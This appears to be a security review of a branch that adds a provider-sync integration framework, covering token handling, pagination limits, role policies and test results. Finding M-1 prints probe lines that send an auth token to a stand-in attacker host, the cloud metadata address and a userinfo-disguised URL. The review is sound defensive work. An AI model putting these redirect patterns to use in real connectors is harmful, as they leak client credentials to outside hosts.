# P3-T01 security review (first review): integration framework

Reviewer: security. Worktree `admin_panel-p3-t01`, branch p3-t01, `git diff 1271808...HEAD` at 60efdb2 (3107e13 plus the coordinator's regenerated `database.ts`, which only adds the new columns and RPC shapes). Nothing committed, nothing remote, no provider called, no `.env*` file read, the shared stack not started or used by me. Database results are from my private `kdb-p3t01s` (fresh `up`, 74 migrations), removed at the end. Runner results are from a Node script outside the repository with a fake fetch and a fake clock. All tokens below are made up.

## Verdict

No High. **Three Medium**, five Low, four Info.

Today no one can get a token out: no person can call a function that returns one, and no `sync-*` function exists yet. The three Mediums are gaps in what the framework enforces for the connectors that will be copied from it. **Fix M-1, M-2 and M-3 before P3-T02 merges**; after that they concern real client tokens.

| # | Severity | Finding |
|---|---|---|
| M-1 | Medium | `ctx.call` sends the token to any https host |
| M-2 | Medium | A connection can name another provider's token |
| M-3 | Medium | A provider that repeats pages in a cycle holds the job for ever, and it looks healthy; no page or size limit |
| L-1 | Low | Some pasted secrets still get through the account box, and then stay in the audit log |
| L-2 | Low | The database's "is the token in this text" check can be blind |
| L-3 | Low | Disconnect or a token change does not stop a run in progress |
| L-4 | Low | An error code may carry an account id or a brand name |
| L-5 | Low | The saved provider cursor is readable by everyone who reads runs |

## Medium

### M-1. Nothing limits where a token is sent

`connector.ts`, `createCall`: the only check on the address is `^https://`. The connector builds the address and passes the Authorization header itself. Probe (fake fetch):

```
CALL https://evil.test/steal -> evil.test auth=sent redirect=error
CALL https://169.254.169.254/latest -> 169.254.169.254 auth=sent redirect=error
CALL https://localhost/x -> localhost auth=sent redirect=error
CALL https://graph.facebook.com@evil.test/x -> evil.test auth=sent redirect=error
CALL http://a.test -> refused not_https
CURSOR scheme-relative ... saved places ["//evil.test/x?a=1",null]
```

Two untrusted values reach that address: the provider's cursor (`//evil.test/x` is accepted and saved, and `new URL(cursor, base)` would change the host) and `account_ref`, which the Portal Admin types (`..` and `x@evil.test` are accepted). Only a comment tells the connector author not to do this. No connector exists, so nothing is exploitable now; that is why this is not High.

**Fix:** a required `hosts: string[]` on `Connector`. `createCall` parses the URL and refuses, before fetching, a host not on the list, a user name or password in the URL, and a port other than 443 (`host_not_allowed`). Refuse a cursor that starts with `//` too. Tests: another host, `good@evil`, `//evil` in a cursor.

### M-2. The `integ_` prefix does not tie a token to its provider

The prefix keeps out the cron secret, the service key and everything else not named `integ_...`, both in the guard and again in `token_stored` for rows written another way. But the Portal Admin can point LinkedIn at the Meta token, and LinkedIn's connector would then send it to LinkedIn:

```
insert (linkedin, secret_ref 'integ_meta') as the Portal Admin   -> ok 1
sync_secret(<the linkedin run>)                                  -> Fixture-Meta-Token-0001
```

A slip in the form is enough. Two connections naming one secret also run side by side, so "one run per token" does not hold.

**Fix:** the name must be `integ_<provider>` or `integ_<provider>_<something>`. Enforce it in the guard **and** in the read path (`sync_connections`, `sync_start`, `run_token`, `call_sync_job`, `stale_sources`), so that it holds whoever wrote the row; the same rule in `connectionEditSchema`. The form's default already has this shape. The test names `integ_youtube_test` and `integ_linkedin_test` fit; `integ_e2e_youtube` in the e2e spec does not and must change.

### M-3. No end to pages, and a page cycle is never noticed

The runner refuses a next page only when it equals the one just read. With `p2 -> p3 -> p2`, or an empty-string `next` (which the fixture pattern reads as "first page"), it goes round until the 40 seconds are spent, saves its place, and the next run goes on in the same circle:

```
CYCLE run 1 partial time_limit  rows_in 400  calls 400   targets asked a
CYCLE run 2 partial time_limit  rows_in 400  calls 800   targets asked a
CYCLE run 3 partial time_limit  rows_in 400  calls 1200  targets asked a     (target b is never read)
EMPTY-NEXT run 1, run 2: the same
```

`partial` counts as a sync, so the connection says "Connected" and the job is never late in `integration_stale`, while every later account goes unread (G-10). For hourly Meta and Google Ads jobs the per-account check does catch it; for the others nothing does. The provider meanwhile receives calls as fast as it answers.

Size: `res.text()` has no limit. A 40 MB answer with 20 million records was read and parsed; an edge function would run out of memory, leave the run open until its lease ends, and do the same again next time.

**Fix:** treat an empty `next` as the end; keep the cursors seen for a target in the run and refuse any repeat (`page_repeats`); cap the pages of one target in a run; refuse an answer over a set size while reading it (`too_large`); fail the target when a resumed run ends at a place an earlier run already saved.

## Low

- **L-1. Pasted secrets.** Refused, and not repeated: whole tokens, a URL or JSON around a token, a leading space, a trailing line break, capitals, `kiganto_cron_secret`. The refusal rolls back, so neither the row nor `audit_log` keeps it, and the web code logs only an error code. **Accepted in `account_ref`:** a 22-character key (the length of a Google Ads developer token), a client secret with a space or a dot in the middle, any secret with an `@` (`@GOCSPX-...`), and `Summer@2026`. `scopes` takes a 32-character lower-case key by direct write. An accepted value is copied to `audit_log`, which is append-only and does not mask `account_ref`: 5 audit rows held a pasted value in the probe. Fix: a shape per provider (digits and dashes for Meta, Google Ads and LinkedIn ids; a real address, one `@` and a domain, for the address kinds), and a fixed list or no write for `scopes`.
- **L-2. The token check in the database.** `shows_token` compares with the token the connection names *now*. After the name was changed during a run, a saved place holding the old token was accepted and stored; after a disconnect it compares with nothing. A JSON secret with a nested value (`{"installed": {"client_secret": ...}}`, the shape Google's download has) is not looked into, in SQL or in `Secret.appearsIn`. The runner's own check uses the token in memory and covers the first two. Fix: walk nested values in both, and refuse a non-empty saved place when there is no token to compare with. An encoded token (base64) passes both checks; accept that.
- **L-3. Disconnect during a run.** `sync_progress` still answers true after `secret_ref` is cleared, so the run goes on with the token in memory for up to about 40 seconds; the page says "Syncing stops". A run on the old token can also mark a newly named one `token_expired` until the next run. Fix: record the secret's name on the run, or have `sync_progress` and the connection update in `sync_finish` require that it has not changed.
- **L-4. Error codes.** `sync_error_code` accepts anything code-shaped: `act_1234567890` and `brand_acme_foods.no_access` are stored as they are, then shown to the Portal Admin, who may not see brands' records. Nothing does this today. Fix: a fixed list of prefixes (`http_`, `graph.`, `google.` and the runner's own codes), numbers only after the dot.
- **L-5. `sync_runs.resume`.** The page asks only for `resume->>target` (our uuid), but a direct read returns the provider's cursor, which can encode an account id. The readers are the Founder, the Business Head and the Portal Admin. Fix: a generated "has more" column, and no column grant on `resume`.

## Info

- **I-1.** The cron signature covers the function's name and the time, not the body, so a captured one is good for another job of the same function for a minute. It only starts a run that the lock and the job list already bound. Pre-existing design.
- **I-2.** `LIVE_CALLS=1` is one name for email, push and syncs. It is set per project, so turning email on also turns on every sync that has a token. Say so in docs/11, or use a second name.
- **I-3.** `sync_progress` extends a lease that has run out if nobody has taken it. Harmless: the row is still the only running one.
- **I-4.** A run that lost its lock has already written its last page before it is told. Harmless while `upsert` is on the natural key, as the contract demands.

## Business Head: recommended policy change

docs/04 §3 gives the Business Head "R" on this row, they already receive the `integration_stale` alert (`rls/24` D-6), whose link opens a page that refuses them, and the user's decision gives them all rights. **Smallest safe change: read only.** In a new migration:

1. `integration_connections_select`: `in ('founder', 'business_head', 'portal_admin')`.
2. `public.integration_health()`: the same three.
3. `can_see_record`, case `integration_connection`: the same three (threads and alerts use it).
4. Web: `integrationsAccess('business_head')` returns `read`; drop the special text on the no-access panel.
5. Tests: `rls/23`, `integrations/01` (two matrices), `page.test.tsx`, `f-integrations.spec.ts`.

Reading shows an account id, a Vault name, a status and dates, never a token. **Leave insert and update with the Portal Admin**: the Founder does not write connections either, and each writer is one more person who can point a token somewhere. If "all rights" is meant to include setting connections up, it is one line in each write policy plus the web role check, but do it only after M-2 and confirm it with the user.

## What was checked and holds

| Area | Result |
|---|---|
| Who gets a token | `sync_secret`, `sync_start`, `sync_progress`, `sync_finish`, `sync_connections`: 42501 for all 14 roles; granted to `service_role` only. `private.run_token` and `vault.decrypted_secrets`: 42501 for all 14. Every function that reads Vault is definer with a fixed `search_path` |
| Lock | The token only for a running run inside its lease; null when finished, expired or stolen. A run closed as `lease_expired` can neither save nor finish |
| Races | Two real sessions: the second waits for the first, then `busy`. Five at once on an expired lease: one `started`, four `busy`, and the dead run closed as `lease_expired` once |
| Direct writes | Connections: insert and update for the Portal Admin only; health columns, `connected_by` and `provider` are refused or overwritten. `sync_runs`: insert, update and delete are 42501 for all 14. Delete on connections: 42501 for all 14 |
| Reads | Connections and `integration_health()`: Founder and Portal Admin. Runs: Founder, Business Head, Portal Admin |
| Token in outputs | `Secret` prints as `[secret]` also under `util.inspect` with hidden fields shown. Network errors, provider texts and connector faults become codes. The store throws a function name and an SQLSTATE only. The alert names a provider and a time or a number of accounts, never a brand. The panel has no token field and gets no token |
| Caller | Signed cron call only, fails closed on a missing or short secret; unknown job 400 |
| `LIVE_CALLS` | Checked before the database is asked for anything; only the exact value `1` |
| Redirects | `redirect: "error"` is set after the connector's own options, so a connector cannot turn it off |
| Provider answers | A number, object or missing `next` fails that target as `connector_error`; no crash and no loop |
| `call_sync_job` | Address and secret from Vault by fixed names; body holds the job name only; owner only |
| G-02 | No delete policy on any of our tables (the two "all" policies found are pg_cron's own). New columns only, on tables with RLS |
| G-05 | No service key in `web/`; the actions run as the signed-in person |
| G-07 | No password or token field; the exception is what L-1 lets through |
| G-12 | Fixtures only, on `.test` hosts; CI gives these tests no network permission |

**Changed existing tests: nothing weakened.** Rule counts go from 15 to 16 and the guard lists gain the new trigger. `rls/23` now updates `account_ref` instead of `last_error` because the latter became the system's, and the refusal is tested in `integrations/01`. The empty-ladder exception names `integration_stale` only. `00_spec_columns` is generated and only grows.

## Runs

Mutants (4, one line each, put back; both files green afterwards):

| Mutant | Result |
|---|---|
| `token_stored` accepts any Vault name | caught: `01_framework` #63 |
| `shows_token` never finds a token | caught: #44, #62, #64 |
| `integration_health` open to every role | caught: #12 |
| `sync_secret` granted to `authenticated` | caught: #1, #2, #5 |

Full suite, `kdb.sh all` on the same database:

```
FAIL auth/session_check.test.sql plan=41 ok=40 not_ok=1 errors=0
not ok 10 - sign-out: the session's refresh tokens went with it
kdb summary: files=108 tests=11658 failed_files=1
```

The one failure is the known gap of the stand-in auth schema (AGENT_RULES), not this branch.

Not run by me: Deno (CI), Playwright (CI), `runner.test.ts` and the web gates (QA). Live providers are untested, by rule.

PASS
